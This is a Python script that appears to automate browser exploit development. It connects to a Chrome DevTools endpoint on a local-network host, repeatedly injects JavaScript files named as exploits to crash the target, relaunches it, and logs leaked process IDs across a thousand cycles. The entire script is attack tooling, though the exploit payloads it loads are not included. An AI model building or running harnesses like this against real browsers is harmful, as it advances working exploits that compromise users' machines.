import subprocess, re, time, json
def run(cmd, timeout=5):
    try:
        return subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=timeout).stdout
    except subprocess.TimeoutExpired:
        return ''
def cdp_alive():
    return 'webSocketDebuggerUrl' in run("curl -s -m 2 http://192.168.9.96:9222/json")
def launch():
    run('timeout 15 python3 work/launch_peter.py >/dev/null 2>&1', timeout=16)
    for _ in range(5):
        time.sleep(1)
        if cdp_alive(): return
def evalpid():
    out=run('timeout 4 node work/cdp_eval.mjs "$(cat /tmp/exploit_pidtid.js)"', timeout=5)
    m=re.search(r'ret=(\d+)', out)
    return int(m.group(1))>>16 if m else None
def outer_pids():
    out=run('timeout 15 node /tmp/get_outer_pids.mjs', timeout=16)
    try:
        return set(json.loads(out.strip().splitlines()[-1]))
    except Exception:
        return set()
def crash():
    run('timeout 1 node work/cdp_eval.mjs "$(cat /tmp/exploit_crash_udf.js)" >/dev/null 2>&1', timeout=2)
    time.sleep(1.0)
if not cdp_alive(): launch()
outer=outer_pids()
log=open('/tmp/fast_crash2.log','a')
for i in range(1000):
    if not cdp_alive(): launch()
    if i % 20 == 0:
        inner=evalpid()
        outer2=outer_pids()
        new=sorted(outer2-outer)
        line=f"cycle {i} inner {inner} outer_max {max(outer2) if outer2 else None} new {new[:10]}"
        print(line, flush=True); log.write(line+'\n'); log.flush()
        outer=outer2
        launch()
    crash()
